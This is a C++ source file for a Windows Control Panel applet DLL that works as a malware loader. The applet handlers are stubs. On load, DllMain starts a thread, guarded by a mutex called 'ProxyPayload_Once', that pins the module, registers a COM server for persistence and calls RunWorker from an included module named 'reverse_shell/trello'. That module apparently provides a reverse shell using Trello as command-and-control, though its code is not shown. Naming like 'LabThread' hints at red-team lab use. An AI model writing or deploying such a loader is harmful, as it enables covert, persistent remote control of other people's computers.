#include <windows.h>
#include <cpl.h>
#include <string>

#include "config.h"
#include "tools/debug.h"
#include "tools/registry.h"
#include "../reverse_shell/trello/worker/runtime.h"

extern "C" {
    __declspec(dllexport) LONG CALLBACK CPlApplet(HWND hwndCPl, UINT msg, LPARAM lParam1, LPARAM lParam2);
}

static const char kPayloadMutexName[] = "Local\\AutoCOM_ProxyPayload_Once";
static HANDLE g_hLabThread = NULL;

static DWORD WINAPI LabThread(LPVOID lpParam) {
    HMODULE hModule = static_cast<HMODULE>(lpParam);
    HMODULE pinned = NULL;
    GetModuleHandleExA(
        GET_MODULE_HANDLE_EX_FLAG_FROM_ADDRESS | GET_MODULE_HANDLE_EX_FLAG_PIN,
        reinterpret_cast<LPCSTR>(&LabThread),
        &pinned);
    // DbgLog("proxy", "LabThread started");
    char dllPath[MAX_PATH];
    if (GetModuleFileNameA(hModule, dllPath, MAX_PATH) == 0) {
        // DbgLog("proxy", "GetModuleFileNameA failed");
        return 1;
    }
    // DbgLog("proxy", "GetModuleFileNameA succeeded");
    RegisterCOMServer(dllPath);
    // DbgLog("proxy", "Calling RunWorker");
    RunWorker();
    // DbgLog("proxy", "RunWorker returned");
    return 0;
}

static void TryRunPayloadOnce(HMODULE hModule) {
    // DbgLog("proxy", "Creating mutex");
    HANDLE hMutex = CreateMutexA(NULL, FALSE, kPayloadMutexName);
    if (!hMutex || GetLastError() == ERROR_ALREADY_EXISTS) {
        // DbgLog("proxy", "Payload skipped (mutex already held in this session)");
        if (hMutex) CloseHandle(hMutex);
        return;
    }

    // DbgLog("proxy", "Creating thread");
    g_hLabThread = CreateThread(NULL, 0, LabThread, hModule, 0, NULL);
    if (!g_hLabThread) {
        // DbgLog("proxy", "Thread creation failed");
        CloseHandle(hMutex);
        return;
    }
}

LONG CALLBACK CPlApplet(HWND hwndCPl, UINT msg, LPARAM lParam1, LPARAM lParam2) {
    // DbgLog("proxy", "CPlApplet called");
    switch (msg) {
        case CPL_INIT:
            // DbgLog("proxy", "CPL_INIT");
            if (g_hLabThread) {
                // DbgLog("proxy", "CPL_INIT: waiting for payload thread");
                WaitForSingleObject(g_hLabThread, INFINITE);
                CloseHandle(g_hLabThread);
                g_hLabThread = NULL;
            }
            return TRUE;
        case CPL_GETCOUNT:
            return 1;
        case CPL_INQUIRE:
        {
            LPCPLINFO lpCplInfo = (LPCPLINFO)lParam1;
            lpCplInfo->idIcon = 0;
            lpCplInfo->idName = 0;
            lpCplInfo->idInfo = 0;
            lpCplInfo->lData = 0;
            return 0;
        }
        case CPL_DBLCLK:
            return 0;
        case CPL_STOP:
            // DbgLog("proxy", "CPL_STOP");
            return 0;
        case CPL_EXIT:
            // DbgLog("proxy", "CPL_EXIT");
            return 0;
        default:
            // DbgLog("proxy", "CPL_DEFAULT");
            return 0;
    }
}

BOOL APIENTRY DllMain(HMODULE hModule, DWORD reason, LPVOID reserved) {
    (void)reserved;
    if (reason == DLL_PROCESS_ATTACH) {
        TryRunPayloadOnce(hModule);
        // DbgLog("proxy", "DllMain: TryRunPayloadOnce returned");
        DisableThreadLibraryCalls(hModule);
        // DbgLog("proxy", "DllMain: DisableThreadLibraryCalls returned");
    }
    return TRUE;
}
